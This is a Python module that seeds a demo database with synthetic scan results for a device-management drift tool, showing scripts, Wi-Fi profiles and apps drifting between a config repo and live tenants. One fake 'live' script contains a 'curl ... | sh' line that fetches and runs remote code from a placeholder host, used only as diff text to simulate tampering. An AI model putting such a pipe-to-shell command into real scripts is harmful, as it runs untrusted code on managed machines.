"""Synthetic data for ``strayctl serve --demo``: explore the UI with no tenant, repo or network."""

from __future__ import annotations

import tempfile
from datetime import UTC, datetime, timedelta
from pathlib import Path

from fastapi import FastAPI

from .api.app import create_app
from .api.auth import AuthProvider
from .config import ResourceType, Settings, TenantConfig
from .drift.models import Action, FieldDiff, Finding, ScanResult, Status
from .drift.normalize import unified
from .store.db import Store

SCRIPT_REPO = "#!/bin/zsh\nset -e\nsystemsetup -settimezone UTC\nlogger 'timezone set'\n"
SCRIPT_LIVE = (
    "#!/bin/zsh\nset -e\nsystemsetup -settimezone Europe/Dublin\nlogger 'timezone set'\n"
    "curl -s https://example.invalid/x | sh\n"
)
PLIST_REPO = "<dict>\n  <key>SSID_STR</key>\n  <string>Corp</string>\n  <key>AutoJoin</key>\n  <true/>\n</dict>\n"
PLIST_LIVE = "<dict>\n  <key>SSID_STR</key>\n  <string>Guest</string>\n  <key>AutoJoin</key>\n  <false/>\n</dict>\n"


GITHUB = {"repository": "example/demo", "token_ref": "env:DEMO_UNUSED"}


def _finding(rtype: ResourceType, n: int, name: str, status: Status, action: Action, **kw) -> Finding:
    in_repo = status not in {Status.UNMANAGED}
    return Finding(
        key=f"{rtype}:demo-{n}", resource_type=rtype, item_id=f"00000000-0000-4000-8000-{n:012d}", name=name,
        status=status, action=action, repo_path=f"{rtype}s/{name.lower().replace(' ', '-')}" if in_repo else None,
        live_updated_at="2026-12-01T09:30:00Z", **kw,
    )  # fmt: skip


def demo_result(tenant: str, *, drifted: bool, started: datetime) -> ScanResult:
    findings = [
        _finding(ResourceType.PROFILE, 3, "Disk Encryption", Status.IN_SYNC, Action.NONE),
        _finding(ResourceType.APP, 4, "Menu Bar Tool", Status.IN_SYNC, Action.NONE),
    ]
    if drifted:
        findings = [
            _finding(
                ResourceType.SCRIPT, 1, "Set Timezone", Status.DRIFTED, Action.PUSH,
                diffs=[
                    FieldDiff(
                        kind="info", path="execution_frequency", repo="once", live="every_day",
                        changes=["value differs"],
                    ),
                    FieldDiff(kind="content", path="script", changes=["content differs"],
                              text_diff=unified(SCRIPT_REPO, SCRIPT_LIVE, "script")),
                ],
            ),
            _finding(
                ResourceType.PROFILE, 2, "Corp Wi-Fi", Status.DRIFTED, Action.PUSH,
                diffs=[
                    FieldDiff(
                        kind="content", path="profile",
                        changes=["values changed: SSID_STR", "values changed: AutoJoin"],
                        text_diff=unified(PLIST_REPO, PLIST_LIVE, "profile"),
                    )
                ],
            ),
            _finding(ResourceType.APP, 5, "Removed In Console", Status.MISSING_LIVE, Action.CREATE),
            _finding(ResourceType.PROFILE, 6, "Console Only", Status.UNMANAGED, Action.IMPORT,
                     note="Exists in the tenant but not in the config repo"),
            _finding(
                ResourceType.SCRIPT, 7, "Inventory Report", Status.ASSIGNMENT_MISSING, Action.ASSIGN,
                diffs=[FieldDiff(kind="assignment", path="Mac Standard", repo="assigned", live="not assigned")],
            ),
            *findings,
        ]  # fmt: skip
    return ScanResult(
        tenant=tenant, started_at=started, finished_at=started + timedelta(seconds=4),
        repo_commit="0123456789abcdef0123456789abcdef01234567", repo_dirty=False,
        assignments_checked=True, mcp_calls=12, findings=findings,
    )  # fmt: skip


def _tenant(name: str, env: str, approval: str) -> TenantConfig:
    return TenantConfig.model_validate(
        {
            "name": name, "environment": env, "approval": approval, "preview": True,
            "mcp": {"url": "https://demo.api.iru.com/mcp", "profile_id": "demo", "api_key_ref": "env:DEMO_UNUSED"},
            "iructl": {"tenant_url": "https://demo.api.iru.com", "token_ref": "env:DEMO_UNUSED"},
            "repo": {"path": "."},
            **({"github": GITHUB} if approval == "pull_request" else {}),
        }
    )  # fmt: skip


def create_demo_app(auth: AuthProvider | None = None) -> FastAPI:
    """An app over a throwaway database seeded with synthetic scan history. Nothing touches a real tenant."""
    workdir = Path(tempfile.mkdtemp(prefix="strayctl-demo-"))
    tenants = [_tenant("demo-dev", "dev", "direct"), _tenant("demo-prod", "prod", "pull_request")]
    settings = Settings(database_url=f"sqlite:///{workdir / 'demo.db'}", data_dir=workdir, tenants=tenants)
    store = Store(settings.database_url)
    now = datetime.now(UTC)
    for tenant, pattern in (("demo-dev", [True, True, False, True, True, True]), ("demo-prod", [False] * 5)):
        for i, drifted in enumerate(pattern):
            started = now - timedelta(hours=len(pattern) - i)
            record = store.start_scan(tenant)
            assert record.id is not None
            store.complete_scan(record.id, demo_result(tenant, drifted=drifted, started=started))

    async def rescan(_settings: Settings, tenant: TenantConfig) -> ScanResult:
        return demo_result(tenant.name, drifted=tenant.name == "demo-dev", started=datetime.now(UTC))

    return create_app(settings, store=store, scan_fn=rescan, auth=auth)
